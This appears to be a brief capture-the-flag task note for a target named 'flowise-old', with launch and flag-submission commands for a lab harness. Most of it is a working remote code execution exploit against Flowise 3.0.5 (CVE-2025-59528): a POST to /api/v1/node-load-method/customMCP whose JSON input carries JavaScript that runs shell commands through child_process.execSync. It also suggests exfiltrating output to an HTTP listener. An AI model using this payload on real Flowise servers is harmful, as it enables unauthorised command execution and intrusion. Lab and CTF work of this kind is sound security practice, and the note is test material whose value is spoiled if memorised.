# flowise-old — Flowise 3.0.5 RCE (CVE-2025-59528), auth disabled
Win: `/readflag`. Local: `./scripts/runlocal.sh flowise-old 17852` (boot ~90s).
PoC (verified pattern):
POST `/api/v1/node-load-method/customMCP`, `Authorization: Bearer x`, JSON
`{"loadMethod":"listActions","inputs":{"mcpServerConfig":"({x:(function(){const cp = process.mainModule.require(\"child_process\");cp.execSync(\"/readflag\");return 1;})()})"}}`
Response may say no actions; the exec happens regardless (flag appears in container/server output). If the
flag does not come back over HTTP, exfil it to an HTTP listener or make the command write it where the
response shows (e.g. `cp /readflag /tmp/x`? no). Prefer `execSync("/readflag")` and look for the output in
the JSON/error; else use a second request to a flow that prints it.
Submit: `python3 scripts/ycc.py submit flowise-old 'flag{...}'`
